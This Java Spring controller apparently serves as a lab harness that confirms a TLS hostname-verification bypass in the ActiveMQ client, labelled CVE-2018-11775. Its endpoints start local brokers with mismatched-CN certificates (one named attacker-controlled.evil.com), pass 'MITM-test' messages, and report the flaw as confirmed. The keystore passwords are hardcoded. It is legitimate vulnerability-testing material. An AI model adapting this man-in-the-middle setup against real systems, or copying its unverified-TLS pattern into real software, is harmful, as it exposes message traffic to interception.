package com.vuln;

import org.apache.activemq.ActiveMQConnectionFactory;
import org.apache.activemq.ActiveMQSslConnectionFactory;
import org.apache.activemq.broker.BrokerService;
import org.apache.activemq.broker.SslBrokerService;
import org.apache.activemq.broker.SslContext;
import org.springframework.web.bind.annotation.*;

import javax.jms.Connection;
import javax.jms.MessageConsumer;
import javax.jms.MessageProducer;
import javax.jms.Session;
import javax.jms.TextMessage;
import javax.net.ssl.*;
import java.io.FileInputStream;
import java.security.KeyStore;
import java.util.*;

@RestController
public class VulnerableController {

    @GetMapping("/api/health")
    public Map<String, Object> health() {
        Map<String, Object> result = new HashMap<>();
        result.put("status", "UP");
        result.put("cve", "CVE-2018-11775");
        result.put("package", "org.apache.activemq:activemq-client:5.15.5");
        result.put("vulnerability", "TLS hostname verification bypass");
        return result;
    }

    /**
     * Test 1: Standard SSL transport - client connects to broker with wrong CN cert.
     * TcpTransportServer.configureServerSocket does NOT set SSLParameters endpoint identification.
     */
    @GetMapping("/vulnerable/test-hostname-bypass")
    public Map<String, Object> testHostnameBypass() {
        Map<String, Object> result = new HashMap<>();
        BrokerService broker = null;

        try {
            // Load keystore with CN=wrong-hostname.example.com
            KeyStore ks = KeyStore.getInstance("JKS");
            ks.load(new FileInputStream("/app/certs/wrong-cn.jks"), "changeit".toCharArray());
            KeyManagerFactory kmf = KeyManagerFactory.getInstance("SunX509");
            kmf.init(ks, "changeit".toCharArray());

            KeyStore ts = KeyStore.getInstance("JKS");
            ts.load(new FileInputStream("/app/certs/trust-wrong.jks"), "changeit".toCharArray());
            TrustManagerFactory tmf = TrustManagerFactory.getInstance("SunX509");
            tmf.init(ts);

            // Create SSL broker with wrong CN cert on random port
            broker = new SslBrokerService();
            broker.setPersistent(false);
            broker.setUseJmx(false);
            broker.setBrokerName("test-wrong-cn");

            SslContext sslCtx = new SslContext(kmf.getKeyManagers(), tmf.getTrustManagers(), null);
            broker.setSslContext(sslCtx);

            // Add SSL connector - TcpTransportServer.configureServerSocket is called here
            broker.addConnector("ssl://0.0.0.0:0?transport.needClientAuth=false");
            broker.start();
            broker.waitUntilStarted();

            int sslPort = broker.getTransportConnectorByScheme("ssl").getPublishableConnectURI().getPort();
            result.put("broker_ssl_port", sslPort);
            result.put("cert_cn", "wrong-hostname.example.com");
            result.put("connecting_to", "localhost:" + sslPort);

            // Client connects to localhost but cert has CN=wrong-hostname.example.com
            // In vulnerable version, hostname is NOT verified
            ActiveMQSslConnectionFactory factory = new ActiveMQSslConnectionFactory(
                "ssl://localhost:" + sslPort
            );
            factory.setTrustStore("/app/certs/trust-wrong.jks");
            factory.setTrustStorePassword("changeit");

            Connection conn = factory.createConnection();
            conn.start();

            // Send and receive a test message to prove full connectivity
            Session session = conn.createSession(false, Session.AUTO_ACKNOWLEDGE);
            javax.jms.Queue queue = session.createQueue("TEST.HOSTNAME.BYPASS");
            MessageProducer producer = session.createProducer(queue);
            producer.send(session.createTextMessage("MITM-test-message"));

            MessageConsumer consumer = session.createConsumer(queue);
            TextMessage received = (TextMessage) consumer.receive(3000);

            result.put("connection_established", true);
            result.put("message_sent", "MITM-test-message");
            result.put("message_received", received != null ? received.getText() : null);
            result.put("hostname_verified", false);
            result.put("vulnerability_confirmed", true);
            result.put("explanation", "Client connected to localhost but accepted cert with CN=wrong-hostname.example.com - no hostname verification");
            result.put("vulnerable_function", "TcpTransportServer.configureServerSocket - no SSLParameters.setEndpointIdentificationAlgorithm()");

            conn.close();
        } catch (Exception e) {
            result.put("connection_established", false);
            result.put("error", e.getClass().getName() + ": " + e.getMessage());
            result.put("vulnerability_confirmed", false);
        } finally {
            stopBroker(broker);
        }
        return result;
    }

    /**
     * Test 2: NIO+SSL transport - tests NIOSSLTransport.initializeStreams
     */
    @GetMapping("/vulnerable/test-nio-transport")
    public Map<String, Object> testNioTransport() {
        Map<String, Object> result = new HashMap<>();
        BrokerService broker = null;

        try {
            KeyStore ks = KeyStore.getInstance("JKS");
            ks.load(new FileInputStream("/app/certs/attacker-cn.jks"), "changeit".toCharArray());
            KeyManagerFactory kmf = KeyManagerFactory.getInstance("SunX509");
            kmf.init(ks, "changeit".toCharArray());

            KeyStore ts = KeyStore.getInstance("JKS");
            ts.load(new FileInputStream("/app/certs/trust-attacker.jks"), "changeit".toCharArray());
            TrustManagerFactory tmf = TrustManagerFactory.getInstance("SunX509");
            tmf.init(ts);

            broker = new SslBrokerService();
            broker.setPersistent(false);
            broker.setUseJmx(false);
            broker.setBrokerName("test-nio-ssl");

            SslContext sslCtx = new SslContext(kmf.getKeyManagers(), tmf.getTrustManagers(), null);
            broker.setSslContext(sslCtx);

            // NIO+SSL connector - NIOSSLTransport.initializeStreams is called
            broker.addConnector("nio+ssl://0.0.0.0:0?transport.needClientAuth=false");
            broker.start();
            broker.waitUntilStarted();

            int nioPort = broker.getTransportConnectorByScheme("nio+ssl").getPublishableConnectURI().getPort();
            result.put("broker_nio_ssl_port", nioPort);
            result.put("cert_cn", "attacker-controlled.evil.com");
            result.put("connecting_to", "localhost:" + nioPort);

            // Client connects via nio+ssl to localhost but cert has CN=attacker-controlled.evil.com
            ActiveMQSslConnectionFactory factory = new ActiveMQSslConnectionFactory(
                "nio+ssl://localhost:" + nioPort
            );
            factory.setTrustStore("/app/certs/trust-attacker.jks");
            factory.setTrustStorePassword("changeit");

            Connection conn = factory.createConnection();
            conn.start();

            Session session = conn.createSession(false, Session.AUTO_ACKNOWLEDGE);
            javax.jms.Queue queue = session.createQueue("TEST.NIO.BYPASS");
            MessageProducer producer = session.createProducer(queue);
            producer.send(session.createTextMessage("NIO-MITM-test"));

            MessageConsumer consumer = session.createConsumer(queue);
            TextMessage received = (TextMessage) consumer.receive(3000);

            result.put("connection_established", true);
            result.put("message_sent", "NIO-MITM-test");
            result.put("message_received", received != null ? received.getText() : null);
            result.put("hostname_verified", false);
            result.put("vulnerability_confirmed", true);
            result.put("explanation", "NIO+SSL client connected to localhost but accepted cert with CN=attacker-controlled.evil.com");
            result.put("vulnerable_function", "NIOSSLTransport.initializeStreams - no SSLParameters.setEndpointIdentificationAlgorithm() on SSLEngine");

            conn.close();
        } catch (Exception e) {
            result.put("connection_established", false);
            result.put("error", e.getClass().getName() + ": " + e.getMessage());
            result.put("vulnerability_confirmed", false);
        } finally {
            stopBroker(broker);
        }
        return result;
    }

    /**
     * Test 3: Verify that different wrong CNs are all accepted (not just specific names)
     */
    @GetMapping("/vulnerable/test-any-cn-accepted")
    public Map<String, Object> testAnyCnAccepted() {
        Map<String, Object> result = new HashMap<>();
        BrokerService broker1 = null;
        BrokerService broker2 = null;

        try {
            // Test with wrong-hostname cert
            KeyStore ks1 = KeyStore.getInstance("JKS");
            ks1.load(new FileInputStream("/app/certs/wrong-cn.jks"), "changeit".toCharArray());
            KeyManagerFactory kmf1 = KeyManagerFactory.getInstance("SunX509");
            kmf1.init(ks1, "changeit".toCharArray());
            KeyStore ts1 = KeyStore.getInstance("JKS");
            ts1.load(new FileInputStream("/app/certs/trust-wrong.jks"), "changeit".toCharArray());
            TrustManagerFactory tmf1 = TrustManagerFactory.getInstance("SunX509");
            tmf1.init(ts1);

            broker1 = new SslBrokerService();
            broker1.setPersistent(false);
            broker1.setUseJmx(false);
            broker1.setBrokerName("test-any-cn-1");
            broker1.setSslContext(new SslContext(kmf1.getKeyManagers(), tmf1.getTrustManagers(), null));
            broker1.addConnector("ssl://0.0.0.0:0?transport.needClientAuth=false");
            broker1.start();
            broker1.waitUntilStarted();
            int port1 = broker1.getTransportConnectorByScheme("ssl").getPublishableConnectURI().getPort();

            ActiveMQSslConnectionFactory f1 = new ActiveMQSslConnectionFactory("ssl://localhost:" + port1);
            f1.setTrustStore("/app/certs/trust-wrong.jks");
            f1.setTrustStorePassword("changeit");
            Connection c1 = f1.createConnection();
            c1.start();
            c1.close();
            result.put("wrong_hostname_cn_accepted", true);

            // Test with attacker cert
            KeyStore ks2 = KeyStore.getInstance("JKS");
            ks2.load(new FileInputStream("/app/certs/attacker-cn.jks"), "changeit".toCharArray());
            KeyManagerFactory kmf2 = KeyManagerFactory.getInstance("SunX509");
            kmf2.init(ks2, "changeit".toCharArray());
            KeyStore ts2 = KeyStore.getInstance("JKS");
            ts2.load(new FileInputStream("/app/certs/trust-attacker.jks"), "changeit".toCharArray());
            TrustManagerFactory tmf2 = TrustManagerFactory.getInstance("SunX509");
            tmf2.init(ts2);

            broker2 = new SslBrokerService();
            broker2.setPersistent(false);
            broker2.setUseJmx(false);
            broker2.setBrokerName("test-any-cn-2");
            broker2.setSslContext(new SslContext(kmf2.getKeyManagers(), tmf2.getTrustManagers(), null));
            broker2.addConnector("ssl://0.0.0.0:0?transport.needClientAuth=false");
            broker2.start();
            broker2.waitUntilStarted();
            int port2 = broker2.getTransportConnectorByScheme("ssl").getPublishableConnectURI().getPort();

            ActiveMQSslConnectionFactory f2 = new ActiveMQSslConnectionFactory("ssl://localhost:" + port2);
            f2.setTrustStore("/app/certs/trust-attacker.jks");
            f2.setTrustStorePassword("changeit");
            Connection c2 = f2.createConnection();
            c2.start();
            c2.close();
            result.put("attacker_cn_accepted", true);

            result.put("vulnerability_confirmed", true);
            result.put("explanation", "Both wrong-hostname.example.com AND attacker-controlled.evil.com certs accepted for localhost connection");

        } catch (Exception e) {
            result.put("error", e.getClass().getName() + ": " + e.getMessage());
            result.put("vulnerability_confirmed", false);
        } finally {
            stopBroker(broker1);
            stopBroker(broker2);
        }
        return result;
    }

    private void stopBroker(BrokerService broker) {
        if (broker != null) {
            try { broker.stop(); broker.waitUntilStopped(); } catch (Exception ignored) {}
        }
    }
}
